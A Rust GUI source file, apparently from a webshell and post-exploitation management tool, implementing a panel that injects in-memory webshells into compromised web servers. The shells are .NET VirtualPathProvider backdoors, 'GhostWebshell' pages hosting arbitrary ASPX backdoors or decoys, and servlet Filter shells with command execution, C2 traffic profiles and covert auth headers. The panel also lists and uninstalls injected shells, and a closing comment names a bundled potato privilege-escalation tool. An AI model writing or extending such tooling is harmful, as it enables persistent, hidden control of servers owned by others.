//! Auto-split tool panel from the monolithic post_ex module.

use super::*;

struct MemshellInjectorState {
    mode: String,
    inject_kind: String,
    ghost_contents: String,
    url_pattern: String,
    filter_name: String,
    c2_profile: String,
    password: String,
    secret_key: String,
    header_name: String,
    confirming_remove: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_create: Option<PendingResult<crate::backend::PublicShellProfile>>,
}

impl Default for MemshellInjectorState {
    fn default() -> Self {
        Self {
            mode: "profile".to_string(),
            inject_kind: "vpp".to_string(),
            ghost_contents: String::new(),
            url_pattern: "/api/report.aspx".to_string(),
            filter_name: "wsnext_ms".to_string(),
            c2_profile: String::new(),
            password: "pass".to_string(),
            secret_key: String::new(),
            header_name: "X-Report-Token".to_string(),
            confirming_remove: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_create: None,
        }
    }
}

pub fn render_memshell_injector(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemshellInjector);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let family = ws_family::family_for_runtime(&runtime_lower);
    let is_dotnet = family.is_some_and(|f| {
        matches!(
            f.id,
            ws_family::FamilyId::CSharp | ws_family::FamilyId::NetCore
        )
    });
    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st
            .url_pattern
            .trim()
            .eq_ignore_ascii_case("/api/report.aspx")
        {
            st.url_pattern = "/api/report.aspx".to_string();
        }
    }

    let mut do_inject = false;
    let mut do_remove = false;
    let mut do_list = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;
    let mut created_target: Option<crate::backend::PublicShellProfile> = None;
    let mut do_create_target = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending_create) {
            match res {
                Ok(saved) => created_target = Some(saved),
                Err(e) => st.error = Some(format!("创建内存马连接目标失败: {e}")),
            }
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("memshell", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("内存马操作失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }
    if let Some(saved) = created_target {
        let label = if saved.remark.trim().is_empty() {
            saved.url.clone()
        } else {
            saved.remark.clone()
        };
        state.toast_success(format!(
            "已创建内存马连接目标: {label}（沿用源目标密码/密钥）"
        ));
        state.push_log(
            LogLevel::Info,
            format!("[{shell_id}] 已创建内存马连接目标 {label}"),
        );
        if !state.shells.iter().any(|s| s.id == saved.id) {
            state.shells.push(saved.clone());
        }
        state.emit_event(UiEvent::RefreshShells);
        state.emit_event(UiEvent::OpenWorkbench {
            shell_id: saved.id.clone(),
            tab: None,
        });
    }

    let (loading_now, confirming_now) = {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        (st.pending.is_some(), st.confirming_remove)
    };
    if confirming_now && ui.input_mut(|i| i.consume_key(Modifiers::NONE, Key::Escape)) {
        state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id)
            .confirming_remove = false;
    } else if !loading_now
        && !confirming_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        do_inject = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            if ui
                .add_enabled_ui(!loading, |ui| secondary_button(ui, &palette, "列出"))
                .inner
                .clicked()
            {
                st.confirming_remove = false;
                do_list = true;
            }
            if ui
                .add_enabled_ui(!loading, |ui| danger_button(ui, &palette, "卸载"))
                .inner
                .clicked()
            {
                st.confirming_remove = true;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "注入内存马")
                            .on_hover_text("执行部署操作 (Ctrl+Enter)")
                    })
                    .inner
                    .clicked()
                {
                    st.confirming_remove = false;
                    do_inject = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前请求");
    }

    // Inline uninstall confirmation bar (TOOLBAR_H=30, danger_soft fill, L3 danger_primary_button).
    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.confirming_remove && st.pending.is_none() {
            let target_name = if is_dotnet {
                if st.url_pattern.trim().is_empty() {
                    "/api/report.aspx".to_string()
                } else {
                    st.url_pattern.trim().to_string()
                }
            } else if st.filter_name.trim().is_empty() {
                "默认 Filter".to_string()
            } else {
                st.filter_name.trim().to_string()
            };
            let bar_resp = Frame::NONE
                .fill(palette.danger_soft)
                .inner_margin(Margin::symmetric(8, 3))
                .show(ui, |ui| {
                    let avail_w = ui.available_width();
                    if avail_w.is_finite() && avail_w > 0.0 {
                        ui.set_min_width(avail_w);
                    }
                    ui.set_min_height((metrics::TOOLBAR_H - 6.0).max(metrics::CONTROL_H));
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                    ui.horizontal(|ui| {
                        paint_icon(ui, IconKind::Alert, 13.0, palette.danger);
                        ui.label(
                            RichText::new(format!(
                                "确认卸载{}「{target_name}」？按 Esc 可取消。",
                                if is_dotnet { "内存马" } else { " Filter" }
                            ))
                            .font(semibold_font_for(ui, metrics::FONT_SM))
                            .color(palette.danger),
                        );
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            if danger_primary_button(ui, &palette, "确认卸载").clicked() {
                                st.confirming_remove = false;
                                do_remove = true;
                            }
                            if secondary_button(ui, &palette, "取消").clicked() {
                                st.confirming_remove = false;
                            }
                        });
                    });
                });
            let r = bar_resp.response.rect;
            ui.painter().line_segment(
                [
                    egui::pos2(r.left(), r.bottom()),
                    egui::pos2(r.right(), r.bottom()),
                ],
                Stroke::new(metrics::STROKE_UI, palette.danger.linear_multiply(0.5)),
            );
        }
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_c2_profile = state
        .find_shell(shell_id)
        .map(|s| s.c2_profile.trim().to_string())
        .unwrap_or_default();
    let mut profile_options: Vec<String> = state.c2_profiles.clone();
    for sample in state.backend.sample_c2_profiles() {
        if !profile_options.iter().any(|n| n == &sample.name) {
            profile_options.push(sample.name);
        }
    }
    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let mut load_ghost_file = false;
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "注入类型:");
                if ghost_button(ui, &palette, "VPP 内存马 (WSNP)", st.inject_kind == "vpp")
                    .clicked()
                {
                    st.inject_kind = "vpp".to_string();
                }
                if ghost_button(
                    ui,
                    &palette,
                    "GhostWebshell 虚拟页面",
                    st.inject_kind == "ghost",
                )
                .clicked()
                {
                    st.inject_kind = "ghost".to_string();
                }
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
            });
            if st.inject_kind == "ghost" {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "页面内容:");
                    if secondary_button(ui, &palette, "从本地文件载入").clicked() {
                        load_ghost_file = true;
                    }
                    status_badge(
                        ui,
                        &palette,
                        &format!("{} 字节", st.ghost_contents.len()),
                        BadgeTone::Neutral,
                    );
                });
                ui.add(
                    egui::TextEdit::multiline(&mut st.ghost_contents)
                        .font(egui::TextStyle::Monospace)
                        .desired_rows(6)
                        .desired_width(f32::INFINITY)
                        .hint_text(
                            "贴入要在该虚拟路径返回的内容，如 ASPX / ASHX / HTML / 文本页面",
                        ),
                );
                ui.label(
                    RichText::new(
                        "说明: GhostWebshell 通过 ASP.NET VirtualPathProvider 在指定虚拟路径直接返回自定义页面内容，不走 WSNP 协议；可托管任意 aspx/ashx/html（如独立后门页、诱饵页或自写脚本）。路径带 .aspx/.ashx 扩展名时由 ASP.NET 编译执行；列表/卸载用于管理已注册的虚拟页面。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 130.0, "留空则不校验请求头");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 140.0, "X-Report-Token");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 140.0, "留空则请求体不加密");
                });
                ui.label(
                    RichText::new(
                        "说明: .NET 内存马通过 ASP.NET VirtualPathProvider 注册，向“路由路径”POST WSNP v1 JSON（请求头 <请求头名称>: <连接密码>，请求体可用通信密钥 XOR）。路由路径需带 ASP.NET 扩展名（如 .aspx，未带扩展名会自动补 .aspx）。注入后可把目标 URL 指向该路径并用当前目标的通信密钥/连接方式访问；“列出/卸载”用于管理已注册的 VirtualPathProvider。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
        if load_ghost_file {
            if let Some(p) = rfd::FileDialog::new()
                .add_filter("Web Page", &["aspx", "ashx", "asp", "html", "htm", "txt"])
                .pick_file()
            {
                match std::fs::read_to_string(&p) {
                    Ok(text) => st.ghost_contents = text,
                    Err(e) => st.error = Some(format!("读取页面文件失败: {e}")),
                }
            }
        }
    } else {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.c2_profile.is_empty() || !profile_options.contains(&st.c2_profile) {
            st.c2_profile =
                if !shell_c2_profile.is_empty() && profile_options.contains(&shell_c2_profile) {
                    shell_c2_profile.clone()
                } else {
                    profile_options.first().cloned().unwrap_or_default()
                };
        }
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "注入类型:");
                if ghost_button(ui, &palette, "流量模板内存马 (推荐)", st.mode == "profile")
                    .clicked()
                {
                    st.mode = "profile".to_string();
                }
                if ghost_button(ui, &palette, "内置 JSON 内存马", st.mode == "json").clicked()
                {
                    st.mode = "json".to_string();
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
                form_label(ui, &palette, "Filter 名称:");
                form_input(ui, &mut st.filter_name, 140.0, "wsnext_ms");
                if st.mode == "profile" {
                    form_label(ui, &palette, "流量模板:");
                    let selected_label = if st.c2_profile.is_empty() {
                        "(无可用流量模板)"
                    } else {
                        st.c2_profile.as_str()
                    };
                    egui::ComboBox::from_id_salt(("memshell_c2_profile", shell_id))
                        .selected_text(selected_label)
                        .width(220.0)
                        .show_ui(ui, |ui| {
                            for name in &profile_options {
                                ui.selectable_value(
                                    &mut st.c2_profile,
                                    name.clone(),
                                    name.as_str(),
                                );
                            }
                        });
                    if !shell_c2_profile.is_empty() && st.c2_profile == shell_c2_profile {
                        status_badge(ui, &palette, "当前目标绑定", BadgeTone::Info);
                    }
                }
            });
            if st.mode == "profile" {
                ui.label(
                    RichText::new(
                        "说明: 可选择任意已保存或内置的流量模板(c2_profile)生成并注入内存马：请求载体、加密链、响应封装均按所选模板生成，认证密钥沿用当前目标（无需手填密码）。注入后点下方按钮可自动用同一密码/密钥/流量模板创建连接目标（URL = 当前 origin + 路由路径）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
                ui.horizontal_wrapped(|ui| {
                    if secondary_button(
                        ui,
                        &palette,
                        "一键创建内存马连接目标（沿用当前目标密码/密钥）",
                    )
                    .clicked()
                    {
                        do_create_target = true;
                    }
                    status_badge(
                        ui,
                        &palette,
                        "注入成功后使用；复用源目标认证密钥",
                        BadgeTone::Neutral,
                    );
                });
                if profile_options.is_empty() {
                    ui.label(
                        RichText::new(
                            "当前没有可用流量模板：请先在流量配置页保存模板，或改用“内置 JSON 内存马”。",
                        )
                        .size(metrics::FONT_XS)
                        .color(palette.warning),
                    );
                }
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 150.0, "留空则不做请求头校验");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 160.0, "留空则请求体不加密");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 150.0, "X-Report-Token");
                });
                ui.label(
                    RichText::new(
                        "说明: 内置 JSON 协议 Filter 内存马，请求头 <请求头名称>: <连接密码>，请求体 JSON（op=ping|exec，可选用通信密钥 XOR）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemshellInjectorState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("ms_inj_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_list || do_inject || do_remove {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending.is_none() {
            if is_dotnet {
                let ghost = st.inject_kind.eq_ignore_ascii_case("ghost");
                if ghost && do_inject && st.ghost_contents.trim().is_empty() {
                    st.error = Some(
                        "GhostWebshell 需要填写页面内容（可直接粘贴或从本地文件载入）".to_string(),
                    );
                } else {
                    let (method, mut args) = if do_list {
                        ("list", json!({}))
                    } else if do_remove {
                        ("remove", json!({}))
                    } else {
                        ("inject", json!({}))
                    };
                    if ghost {
                        if do_inject {
                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                            args["contents"] = Value::String(st.ghost_contents.clone());
                            args["type"] = Value::String("aspx".to_string());
                        }
                        if do_remove {
                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("ghostwebshell.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "ghostwebshell",
                            build_module_params(method, args),
                        ));
                    } else {
                        if do_inject {
                            args["type"] = Value::String("vpp".to_string());
                            args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                            args["password"] = Value::String(st.password.trim().to_string());
                            if !st.secret_key.trim().is_empty() {
                                args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                            }
                            args["headerName"] = Value::String(st.header_name.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("memshell.dotnet.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "memshell",
                            build_module_params(method, args),
                        ));
                    }
                }
            } else if do_inject && st.mode == "profile" {
                let prof = st.c2_profile.trim().to_string();
                if prof.is_empty() {
                    st.error = Some("请选择流量模板(c2_profile)".to_string());
                } else {
                    let url = st.url_pattern.trim().to_string();
                    let filter = st.filter_name.trim().to_string();
                    st.error = None;
                    st.last_meta = Some(format!("memshell.injectProfile · {prof}"));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.memshell_inject_profile(shell_id, url, filter, prof));
                }
            } else {
                let (method, mut args) = if do_list {
                    ("list", json!({}))
                } else if do_remove {
                    ("remove", json!({}))
                } else {
                    ("inject", json!({}))
                };
                if do_inject {
                    args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                    args["password"] = Value::String(st.password.trim().to_string());
                    if !st.secret_key.trim().is_empty() {
                        args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                    }
                    args["headerName"] = Value::String(st.header_name.trim().to_string());
                }
                if (do_inject || do_remove) && !st.filter_name.trim().is_empty() {
                    args["filterName"] = Value::String(st.filter_name.trim().to_string());
                }
                st.error = None;
                st.last_meta = Some(format!("memshell.{method}"));
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "memshell",
                    build_module_params(method, args),
                ));
            }
        }
    }

    if do_create_target {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending_create.is_none() {
            let url = st.url_pattern.trim().to_string();
            let filter = st.filter_name.trim().to_string();
            let prof = st.c2_profile.trim().to_string();
            if prof.is_empty() {
                st.error = Some("请选择流量模板(c2_profile)".to_string());
            } else {
                st.error = None;
                st.pending_create =
                    Some(backend.memshell_create_target(shell_id, url, filter, prof));
            }
        }
    }
}

// ---------------------------------------------------------------------------
// 5. PotatoToolTab: .NET potato privilege escalation (bundled WsPotato.exe)
// ---------------------------------------------------------------------------
